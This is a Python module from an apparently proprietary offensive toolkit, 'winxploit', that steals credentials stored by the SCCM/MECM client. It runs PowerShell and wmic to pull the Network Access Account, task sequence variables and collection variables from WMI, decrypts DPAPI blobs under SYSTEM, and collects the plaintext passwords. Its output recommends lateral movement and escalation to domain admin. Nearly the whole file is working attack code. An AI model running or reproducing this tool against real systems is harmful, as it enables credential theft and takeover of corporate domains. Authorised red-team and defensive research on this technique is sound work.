"""
winxploit.modules.ad.sccm.credential_extraction - SCCM Credential Theft
=========================================================================

Extracts credentials stored by SCCM/MECM:

1. Network Access Account (NAA): Stored in WMI under
   root\\ccm\\policy\\Machine\\ActualConfig, obfuscated with DPAPI.
2. Task Sequence variables: May contain plaintext passwords.
3. Collection variables: Per-device or per-collection secrets.
4. PXE boot media passwords: Stored in boot images.

Requires: Local admin on an SCCM client machine.

MITRE ATT&CK: T1552.006 (Unsecured Credentials: Group Policy Preferences)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# WMI class and namespace constants
# ---------------------------------------------------------------------------

# WMI namespace for SCCM client policy.
_POLICY_NAMESPACE = "root\\ccm\\policy\\Machine\\ActualConfig"

# WMI class that stores the Network Access Account.
_NAA_CLASS = "CCM_NetworkAccessAccount"

# WMI class for task sequence environment variables.
_TS_ENV_CLASS = "CCM_TaskSequence"

# WMI class for collection variables.
_COLLECTION_VAR_CLASS = "CCM_CollectionVariable"

# WMI namespace for task sequence execution.
_TS_EXEC_NAMESPACE = "root\\ccm\\policy\\Machine\\ActualConfig"

# Registry path for SCCM client identification.
_SMS_REG_PATH = r"HKLM\SOFTWARE\Microsoft\SMS"
_CCM_REG_PATH = r"HKLM\SOFTWARE\Microsoft\CCM"

# Pattern to match DPAPI-protected NAA blobs (hex-encoded).
_NAA_BLOB_PATTERN = re.compile(r"([0-9A-Fa-f]{32,})")

# Pattern for plaintext password indicators in task sequences.
_PASSWORD_INDICATORS = [
    "OSDLocalAdminPassword",
    "OSDDomainOUName",
    "_SMSTSReserved1",
    "_SMSTSReserved2",
    "OSDJoinPassword",
    "OSDNetworkJoinType",
    "_OSDDetectedWinDir",
]


class SCCMCredentialExtraction(BaseModule):
    """Extract credentials stored by the SCCM/MECM client agent.

    Targets the Network Access Account (NAA), task sequence variables,
    and collection variables stored in WMI on SCCM-managed machines.
    The NAA is particularly valuable because it is often configured
    with domain-level access and the credentials are stored on every
    SCCM client.

    Typical usage::

        use ad/sccm/credential_extraction
        set SESSION 1
        set METHOD all
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/sccm/credential_extraction"
    description = (
        "Extract SCCM-stored credentials: Network Access Account, task "
        "sequence variables, and collection variables from WMI"
    )
    authors = [
        "Adam Chester (@_xpn_)",
        "Chris Thompson (@_Mayyhem)",
        "Duane Michael (@subat0mik)",
        "Hackchive Labs",
    ]
    references = [
        "https://blog.xpnsec.com/unobfuscating-network-access-accounts/",
        "https://github.com/Mayyhem/SharpSCCM",
        "https://posts.specterops.io/sccm-hierarchy-takeover-41929c61e6b4",
        "https://attack.mitre.org/techniques/T1552/006/",
    ]
    mitre_attack = ["T1552.006"]
    target_os = ["Windows"]
    required_privileges = ["SeDebugPrivilege", "LocalAdmin"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "WMI queries to root\\ccm\\policy\\Machine\\ActualConfig",
        "Potential DPAPI blob access (may trigger SIEM alerts)",
        "Registry reads under HKLM\\SOFTWARE\\Microsoft\\SMS",
        "PowerShell script execution (ScriptBlock logging may capture)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Active session ID on SCCM client machine",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="METHOD",
            description="Extraction method: naa, task_sequence, collection_vars, or all",
            option_type=OptionType.ENUM,
            required=True,
            default="all",
            choices=["naa", "task_sequence", "collection_vars", "all"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that the SCCM client is installed on the target machine.

        Checks for the ``root\\ccm`` WMI namespace and SCCM registry keys.
        """
        try:
            # Check WMI namespace existence.
            ps_check = (
                "if (Get-WmiObject -Namespace 'root\\ccm' -Class SMS_Client "
                "-ErrorAction SilentlyContinue) { Write-Output 'SCCM_CLIENT_FOUND' } "
                "else { Write-Output 'SCCM_CLIENT_NOT_FOUND' }"
            )
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "SCCM_CLIENT_FOUND" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        "SCCM client agent is installed. WMI namespace "
                        "root\\ccm is accessible. Credential extraction can proceed."
                    ),
                )

            # Fallback: check registry.
            reg_cmd = f'reg query "{_SMS_REG_PATH}" /ve 2>nul'
            result = await session.execute(reg_cmd)
            raw = result if isinstance(result, str) else result.stdout

            if "SMS" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.7,
                    details=(
                        "SCCM registry keys found but WMI namespace check failed. "
                        "Client may be partially installed."
                    ),
                )

            return CheckResult.not_vulnerable(
                details="SCCM client is not installed on this machine"
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"SCCM client check failed: {exc}",
                requirements=[
                    "Local admin on SCCM client machine",
                    "WMI access to root\\ccm namespace",
                ],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract SCCM-stored credentials from the local client."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        method = self.get_option("METHOD")

        output_lines.append("=" * 72)
        output_lines.append("  SCCM/MECM Credential Extraction")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Method: {method}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "method": method,
            "naa_found": False,
            "naa_credentials": [],
            "task_sequence_vars": [],
            "collection_vars": [],
        }

        try:
            # ---------------------------------------------------------------
            # Network Access Account (NAA) extraction
            # ---------------------------------------------------------------
            if method in ("naa", "all"):
                output_lines.append("[*] Phase 1: Network Access Account (NAA) extraction ...")
                output_lines.append("")
                await self._extract_naa(
                    session, output_lines, credentials, artifacts, structured,
                )

            # ---------------------------------------------------------------
            # Task Sequence variable extraction
            # ---------------------------------------------------------------
            if method in ("task_sequence", "all"):
                output_lines.append("[*] Phase 2: Task Sequence variable extraction ...")
                output_lines.append("")
                await self._extract_task_sequence(
                    session, output_lines, credentials, structured,
                )

            # ---------------------------------------------------------------
            # Collection variable extraction
            # ---------------------------------------------------------------
            if method in ("collection_vars", "all"):
                output_lines.append("[*] Phase 3: Collection variable extraction ...")
                output_lines.append("")
                await self._extract_collection_vars(
                    session, output_lines, credentials, structured,
                )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  CREDENTIAL EXTRACTION RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(
                f"  NAA credentials found:     {len(structured['naa_credentials'])}"
            )
            output_lines.append(
                f"  Task sequence vars found:  {len(structured['task_sequence_vars'])}"
            )
            output_lines.append(
                f"  Collection vars found:     {len(structured['collection_vars'])}"
            )
            output_lines.append(
                f"  Total credentials:         {len(credentials)}"
            )
            output_lines.append("")

            if credentials:
                output_lines.append("  Extracted credentials:")
                for cred in credentials:
                    output_lines.append(
                        f"    [{cred.cred_type}] {cred.domain}\\{cred.username}"
                    )
                output_lines.append("")
                output_lines.append("  Next steps:")
                output_lines.append(
                    "    - Use NAA creds for lateral movement or AD enumeration"
                )
                output_lines.append(
                    "    - If NAA has excessive privileges, pivot to domain admin"
                )
                output_lines.append(
                    "    - Check task sequence passwords for deployment accounts"
                )
            else:
                output_lines.append("  No plaintext credentials extracted.")
                output_lines.append("  DPAPI blobs may need offline decryption.")

            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("SCCM credential extraction failed: %s", exc)
            return ModuleResult.failure(
                error=f"SCCM credential extraction failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1552.006"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "ad/sccm/admin_abuse",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # NAA extraction
    # ======================================================================

    async def _extract_naa(
        self,
        session: Any,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Extract the Network Access Account from WMI.

        The NAA is stored in the ``CCM_NetworkAccessAccount`` class under
        ``root\\ccm\\policy\\Machine\\ActualConfig``.  The username and
        password are hex-encoded and DPAPI-protected.
        """
        output_lines.append("  [*] Querying WMI for CCM_NetworkAccessAccount ...")

        # PowerShell query for NAA -- try Get-WmiObject first.
        ps_naa = (
            "$naa = Get-WmiObject -Namespace 'root\\ccm\\policy\\Machine\\ActualConfig' "
            "-Class CCM_NetworkAccessAccount -ErrorAction SilentlyContinue; "
            "if ($naa) { "
            "foreach ($n in $naa) { "
            "Write-Output \"NAA_ENTRY\"; "
            "Write-Output \"NetworkAccessUsername=$($n.NetworkAccessUsername)\"; "
            "Write-Output \"NetworkAccessPassword=$($n.NetworkAccessPassword)\" "
            "} "
            "} else { Write-Output 'NAA_NOT_FOUND' }"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_naa}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "NAA_NOT_FOUND" in raw:
                output_lines.append(
                    "  [-] No Network Access Account configured on this client"
                )

                # Fallback: try wmic.
                output_lines.append("  [*] Trying wmic fallback ...")
                wmic_cmd = (
                    'wmic /namespace:\\\\root\\ccm\\policy\\Machine\\ActualConfig '
                    'path CCM_NetworkAccessAccount get '
                    'NetworkAccessUsername,NetworkAccessPassword /value'
                )
                result = await session.execute(wmic_cmd)
                raw = result if isinstance(result, str) else result.stdout

                if "NetworkAccessUsername=" in raw:
                    output_lines.append("  [+] NAA found via wmic fallback")
                else:
                    return

            # Parse the NAA entries.
            naa_entries = _parse_naa_output(raw)

            for entry in naa_entries:
                naa_user = entry.get("username", "")
                naa_pass = entry.get("password", "")

                output_lines.append(f"  [+] NAA Username (raw): {naa_user[:80]}...")
                output_lines.append(f"  [+] NAA Password (raw): {naa_pass[:80]}...")

                structured["naa_found"] = True

                # Attempt to decode the hex-encoded values.
                decoded_user = _try_decode_naa_value(naa_user)
                decoded_pass = _try_decode_naa_value(naa_pass)

                if decoded_user:
                    output_lines.append(f"  [+] Decoded NAA username: {decoded_user}")
                if decoded_pass:
                    output_lines.append(f"  [+] Decoded NAA password: {decoded_pass}")

                naa_record = {
                    "raw_username": naa_user,
                    "raw_password": naa_pass,
                    "decoded_username": decoded_user,
                    "decoded_password": decoded_pass,
                }
                structured["naa_credentials"].append(naa_record)

                # If we got a decoded plaintext credential, add it.
                if decoded_user and decoded_pass:
                    # Parse domain\user format.
                    if "\\" in decoded_user:
                        cred_domain, cred_user = decoded_user.split("\\", 1)
                    elif "@" in decoded_user:
                        cred_user, cred_domain = decoded_user.split("@", 1)
                    else:
                        cred_domain = "."
                        cred_user = decoded_user

                    credentials.append(CredentialInfo(
                        cred_type="plaintext",
                        domain=cred_domain,
                        username=cred_user,
                        value=decoded_pass,
                        source="SCCM Network Access Account (NAA)",
                    ))
                    output_lines.append(
                        f"  [+] Credential stored: {cred_domain}\\{cred_user}"
                    )
                else:
                    # Could not decode -- the blob is DPAPI-protected.
                    output_lines.append(
                        "  [!] NAA values are DPAPI-protected. Attempting DPAPI "
                        "decryption via SYSTEM context ..."
                    )
                    await self._try_dpapi_decrypt(
                        session, naa_user, naa_pass,
                        output_lines, credentials, artifacts, structured,
                    )

        except Exception as exc:
            output_lines.append(f"  [!] NAA extraction error: {exc}")
            _logger.debug("NAA extraction failed: %s", exc, exc_info=True)

        output_lines.append("")

    async def _try_dpapi_decrypt(
        self,
        session: Any,
        naa_user_blob: str,
        naa_pass_blob: str,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Attempt DPAPI decryption of NAA blobs using SYSTEM context.

        The SCCM client encrypts the NAA with DPAPI under the SYSTEM
        account context.  If we are running as SYSTEM, we can decrypt.
        """
        # Build PowerShell DPAPI decryption script.
        ps_dpapi = (
            "Add-Type -AssemblyName System.Security; "
            "function Unprotect-SCCMBlob { param([string]$blob) "
            "try { "
            "$bytes = [byte[]]::new($blob.Length / 2); "
            "for ($i = 0; $i -lt $blob.Length; $i += 2) { "
            "$bytes[$i/2] = [Convert]::ToByte($blob.Substring($i, 2), 16) }; "
            "$decrypted = [System.Security.Cryptography.ProtectedData]::"
            "Unprotect($bytes, $null, "
            "[System.Security.Cryptography.DataProtectionScope]::LocalMachine); "
            "return [System.Text.Encoding]::Unicode.GetString($decrypted) "
            "} catch { return \"DPAPI_DECRYPT_FAILED:$($_.Exception.Message)\" } }; "
        )

        # Extract the hex blob portion (skip the policy wrapper).
        user_hex = _extract_hex_blob(naa_user_blob)
        pass_hex = _extract_hex_blob(naa_pass_blob)

        if not user_hex or not pass_hex:
            output_lines.append(
                "  [!] Could not extract hex blobs from NAA values"
            )
            return

        ps_cmd = (
            f"{ps_dpapi}"
            f"$u = Unprotect-SCCMBlob -blob '{user_hex}'; "
            f"$p = Unprotect-SCCMBlob -blob '{pass_hex}'; "
            f"Write-Output \"DPAPI_USER:$u\"; "
            f"Write-Output \"DPAPI_PASS:$p\""
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmd}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            dpapi_user = ""
            dpapi_pass = ""

            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("DPAPI_USER:"):
                    dpapi_user = line.split(":", 1)[1].strip()
                elif line.startswith("DPAPI_PASS:"):
                    dpapi_pass = line.split(":", 1)[1].strip()

            if "DPAPI_DECRYPT_FAILED" in dpapi_user or "DPAPI_DECRYPT_FAILED" in dpapi_pass:
                output_lines.append(
                    "  [!] DPAPI decryption failed -- may not be running as SYSTEM"
                )
                output_lines.append(
                    "  [!] Save blobs for offline decryption with DPAPI masterkeys"
                )
                return

            if dpapi_user and dpapi_pass:
                output_lines.append(f"  [+] DPAPI decrypted username: {dpapi_user}")
                output_lines.append(f"  [+] DPAPI decrypted password: {dpapi_pass}")

                if "\\" in dpapi_user:
                    cred_domain, cred_user = dpapi_user.split("\\", 1)
                elif "@" in dpapi_user:
                    cred_user, cred_domain = dpapi_user.split("@", 1)
                else:
                    cred_domain = "."
                    cred_user = dpapi_user

                credentials.append(CredentialInfo(
                    cred_type="plaintext",
                    domain=cred_domain,
                    username=cred_user,
                    value=dpapi_pass,
                    source="SCCM NAA (DPAPI decrypted)",
                ))

                # Update structured data.
                for naa_rec in structured.get("naa_credentials", []):
                    if not naa_rec.get("decoded_username"):
                        naa_rec["decoded_username"] = dpapi_user
                        naa_rec["decoded_password"] = dpapi_pass
                        break

        except Exception as exc:
            output_lines.append(f"  [!] DPAPI decryption error: {exc}")
            _logger.debug("DPAPI decryption failed: %s", exc, exc_info=True)

    # ======================================================================
    # Task Sequence variable extraction
    # ======================================================================

    async def _extract_task_sequence(
        self,
        session: Any,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        structured: dict[str, Any],
    ) -> None:
        """Extract task sequence variables that may contain passwords.

        Task sequences can store plaintext passwords in variables like
        ``_SMSTSReserved1``, ``OSDLocalAdminPassword``, ``OSDJoinPassword``,
        and custom variables.
        """
        output_lines.append(
            "  [*] Querying WMI for task sequence policies ..."
        )

        # Query task sequence policies.
        ps_ts = (
            "Get-WmiObject -Namespace 'root\\ccm\\policy\\Machine\\ActualConfig' "
            "-Class CCM_TaskSequence -ErrorAction SilentlyContinue | "
            "ForEach-Object { "
            "Write-Output 'TS_ENTRY'; "
            "Write-Output \"TS_Name=$($_.ADV_AdvertisementID)\"; "
            "Write-Output \"TS_PackageID=$($_.PKG_PackageID)\"; "
            "Write-Output \"TS_Sequence=$($_.TS_Sequence)\" }"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_ts}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "TS_ENTRY" not in raw:
                output_lines.append(
                    "  [-] No task sequence policies found on this client"
                )
            else:
                ts_count = raw.count("TS_ENTRY")
                output_lines.append(
                    f"  [+] Found {ts_count} task sequence(s)"
                )

                # Parse task sequence entries for password indicators.
                for indicator in _PASSWORD_INDICATORS:
                    if indicator.lower() in raw.lower():
                        output_lines.append(
                            f"  [+] Password indicator found: {indicator}"
                        )

                # Extract potential variable values.
                ts_vars = _parse_ts_variables(raw)
                for var in ts_vars:
                    structured["task_sequence_vars"].append(var)
                    if var.get("sensitive"):
                        output_lines.append(
                            f"  [+] Sensitive TS var: {var['name']} = {var['value'][:40]}..."
                        )
                        credentials.append(CredentialInfo(
                            cred_type="plaintext",
                            domain=".",
                            username=f"TS_{var['name']}",
                            value=var["value"],
                            source=f"SCCM Task Sequence variable: {var['name']}",
                        ))

        except Exception as exc:
            output_lines.append(f"  [!] Task sequence extraction error: {exc}")
            _logger.debug("Task sequence extraction failed: %s", exc, exc_info=True)

        # Also check _SMSTSReserved environment variables.
        output_lines.append(
            "  [*] Checking for _SMSTSReserved environment variables ..."
        )

        try:
            ps_reserved = (
                "Get-WmiObject -Namespace 'root\\ccm\\policy\\Machine\\ActualConfig' "
                "-Class CCM_Policy -ErrorAction SilentlyContinue | "
                "Where-Object { $_.PolicyID -like '*TaskSequence*' } | "
                "ForEach-Object { "
                "Write-Output \"POLICY:$($_.PolicyID):$($_.PolicyCategory)\" }"
            )
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_reserved}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            policy_count = raw.count("POLICY:")
            if policy_count:
                output_lines.append(
                    f"  [+] Found {policy_count} task sequence-related policies"
                )
            else:
                output_lines.append(
                    "  [-] No task sequence policies in ActualConfig"
                )

        except Exception as exc:
            output_lines.append(f"  [!] TS reserved check error: {exc}")

        output_lines.append("")

    # ======================================================================
    # Collection variable extraction
    # ======================================================================

    async def _extract_collection_vars(
        self,
        session: Any,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        structured: dict[str, Any],
    ) -> None:
        """Extract SCCM collection variables from WMI.

        Collection variables are per-device or per-collection secrets that
        can include credentials, connection strings, or API keys.
        """
        output_lines.append(
            "  [*] Querying WMI for collection variables ..."
        )

        ps_coll = (
            "Get-WmiObject -Namespace 'root\\ccm\\policy\\Machine\\ActualConfig' "
            "-Class CCM_CollectionVariable -ErrorAction SilentlyContinue | "
            "ForEach-Object { "
            "Write-Output 'CV_ENTRY'; "
            "Write-Output \"CV_Name=$($_.Name)\"; "
            "Write-Output \"CV_Value=$($_.Value)\"; "
            "Write-Output \"CV_IsMasked=$($_.IsMasked)\" }"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_coll}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "CV_ENTRY" not in raw:
                output_lines.append(
                    "  [-] No collection variables found on this client"
                )

                # Fallback: try wmic.
                wmic_cmd = (
                    'wmic /namespace:\\\\root\\ccm\\policy\\Machine\\ActualConfig '
                    'path CCM_CollectionVariable get Name,Value,IsMasked /value'
                )
                result = await session.execute(wmic_cmd)
                raw = result if isinstance(result, str) else result.stdout

                if "Name=" not in raw:
                    return

                output_lines.append("  [+] Collection variables found via wmic")

            # Parse collection variable entries.
            cv_entries = _parse_collection_vars(raw)

            for entry in cv_entries:
                var_name = entry.get("name", "")
                var_value = entry.get("value", "")
                is_masked = entry.get("is_masked", False)

                structured["collection_vars"].append(entry)

                if is_masked:
                    output_lines.append(
                        f"  [+] Collection var (masked): {var_name} = [PROTECTED]"
                    )
                else:
                    output_lines.append(
                        f"  [+] Collection var: {var_name} = {var_value}"
                    )

                # Check if the variable looks like a credential.
                name_lower = var_name.lower()
                if any(kw in name_lower for kw in (
                    "password", "pass", "pwd", "secret", "key", "token",
                    "credential", "cred",
                )):
                    credentials.append(CredentialInfo(
                        cred_type="plaintext",
                        domain=".",
                        username=f"CollVar_{var_name}",
                        value=var_value,
                        source=f"SCCM Collection Variable: {var_name}",
                    ))
                    output_lines.append(
                        f"  [+] Credential extracted from collection var: {var_name}"
                    )

        except Exception as exc:
            output_lines.append(f"  [!] Collection variable extraction error: {exc}")
            _logger.debug("Collection var extraction failed: %s", exc, exc_info=True)

        output_lines.append("")


# ---------------------------------------------------------------------------
# Module-level helper functions
# ---------------------------------------------------------------------------


def _parse_naa_output(raw: str) -> list[dict[str, str]]:
    """Parse NAA query output into a list of username/password dicts."""
    entries: list[dict[str, str]] = []
    current: dict[str, str] = {}

    for line in raw.splitlines():
        line = line.strip()

        if line == "NAA_ENTRY":
            if current:
                entries.append(current)
            current = {}
        elif line.startswith("NetworkAccessUsername="):
            current["username"] = line.split("=", 1)[1].strip()
        elif line.startswith("NetworkAccessPassword="):
            current["password"] = line.split("=", 1)[1].strip()

    if current:
        entries.append(current)

    return entries


def _try_decode_naa_value(value: str) -> str | None:
    """Attempt to decode an NAA hex-encoded value.

    The NAA values may be hex-encoded Unicode strings (without DPAPI
    protection in older SCCM versions) or DPAPI-protected blobs.
    Returns the decoded plaintext if possible, else ``None``.
    """
    if not value:
        return None

    # Strip any XML/policy wrapper text.
    hex_match = _NAA_BLOB_PATTERN.search(value)
    if not hex_match:
        return None

    hex_str = hex_match.group(1)

    try:
        raw_bytes = bytes.fromhex(hex_str)
        # Try UTF-16LE decoding (Windows Unicode).
        decoded = raw_bytes.decode("utf-16-le", errors="replace")
        # Check if the result looks like a valid string.
        if decoded.isprintable() and len(decoded) > 1:
            return decoded.rstrip("\x00")
    except (ValueError, UnicodeDecodeError):
        pass

    return None


def _extract_hex_blob(value: str) -> str | None:
    """Extract the hex blob from an NAA value string.

    Strips any policy wrapper XML and returns the raw hex string.
    """
    if not value:
        return None

    hex_match = _NAA_BLOB_PATTERN.search(value)
    if hex_match:
        return hex_match.group(1)

    return None


def _parse_ts_variables(raw: str) -> list[dict[str, Any]]:
    """Parse task sequence output for sensitive variable values."""
    variables: list[dict[str, Any]] = []

    for line in raw.splitlines():
        line = line.strip()

        if line.startswith("TS_Sequence="):
            sequence_data = line.split("=", 1)[1]

            # Look for password indicators in the sequence XML.
            for indicator in _PASSWORD_INDICATORS:
                pattern = re.compile(
                    rf"{re.escape(indicator)}\s*[=:]\s*(.+?)(?:\s|<|$)",
                    re.IGNORECASE,
                )
                match = pattern.search(sequence_data)
                if match:
                    variables.append({
                        "name": indicator,
                        "value": match.group(1).strip(),
                        "sensitive": True,
                    })

    return variables


def _parse_collection_vars(raw: str) -> list[dict[str, Any]]:
    """Parse collection variable output into a list of dicts."""
    entries: list[dict[str, Any]] = []
    current: dict[str, Any] = {}

    for line in raw.splitlines():
        line = line.strip()

        if line == "CV_ENTRY":
            if current:
                entries.append(current)
            current = {}
        elif line.startswith("CV_Name="):
            current["name"] = line.split("=", 1)[1].strip()
        elif line.startswith("CV_Value="):
            current["value"] = line.split("=", 1)[1].strip()
        elif line.startswith("CV_IsMasked="):
            val = line.split("=", 1)[1].strip().lower()
            current["is_masked"] = val in ("true", "1", "yes")
        elif line.startswith("Name="):
            # wmic format.
            current["name"] = line.split("=", 1)[1].strip()
        elif line.startswith("Value="):
            current["value"] = line.split("=", 1)[1].strip()
        elif line.startswith("IsMasked="):
            val = line.split("=", 1)[1].strip().lower()
            current["is_masked"] = val in ("true", "1", "yes")

    if current:
        entries.append(current)

    return entries
